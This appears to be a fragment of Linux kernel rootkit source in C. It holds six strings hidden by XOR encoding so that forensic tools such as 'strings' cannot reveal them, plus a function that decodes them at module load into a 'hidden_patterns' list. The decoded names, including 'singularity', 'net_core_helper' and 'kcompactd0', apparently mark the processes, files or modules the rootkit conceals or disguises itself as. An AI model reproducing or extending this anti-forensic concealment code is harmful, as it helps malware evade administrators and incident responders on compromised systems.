#include <linux/string.h>

/*
 * XOR-obfuscated hidden_patterns[]: prevents `strings` from dumping them
 * out of .rodata.  Decoded once at module init by nch_decode_patterns().
 */

#define NCH_XOR_KEY     0x5A
#define NCH_PAT_COUNT   6

/* Each array is the plaintext XOR'd byte-by-byte with NCH_XOR_KEY,
 * plus a 0x00 terminator (0x00 ^ 0x5A would be 0x5A, but we keep
 * the terminator literal so strlen still works after in-place decode). */
static unsigned char _enc_pat_0[] = { 0x30, 0x33, 0x28, 0x3b, 0x00 };
static unsigned char _enc_pat_1[] = { 0x29, 0x33, 0x34, 0x3d, 0x2f, 0x36, 0x3b, 0x28, 0x33, 0x2e, 0x23, 0x00 };
static unsigned char _enc_pat_2[] = { 0x34, 0x3f, 0x2e, 0x05, 0x39, 0x35, 0x28, 0x3f, 0x05, 0x32, 0x3f, 0x36, 0x2a, 0x3f, 0x28, 0x00 };
static unsigned char _enc_pat_3[] = { 0x35, 0x38, 0x36, 0x33, 0x2c, 0x33, 0x3b, 0x2e, 0x3f, 0x00 };
static unsigned char _enc_pat_4[] = { 0x37, 0x3b, 0x2e, 0x32, 0x3f, 0x2f, 0x20, 0x00 };
static unsigned char _enc_pat_5[] = { 0x31, 0x39, 0x35, 0x37, 0x2a, 0x3b, 0x39, 0x2e, 0x3e, 0x6a, 0x00 };

static unsigned char *_enc_pats[NCH_PAT_COUNT] = {
    _enc_pat_0, _enc_pat_1, _enc_pat_2,
    _enc_pat_3, _enc_pat_4, _enc_pat_5,
};

/* NULL-terminated pointer array — consumers iterate until NULL. */
const char *hidden_patterns[NCH_PAT_COUNT + 1];

void nch_decode_patterns(void)
{
    int i;

    for (i = 0; i < NCH_PAT_COUNT; i++) {
        unsigned char *p = _enc_pats[i];
        while (*p) {
            *p ^= NCH_XOR_KEY;
            p++;
        }
        hidden_patterns[i] = (const char *)_enc_pats[i];
    }
    hidden_patterns[NCH_PAT_COUNT] = NULL;
}
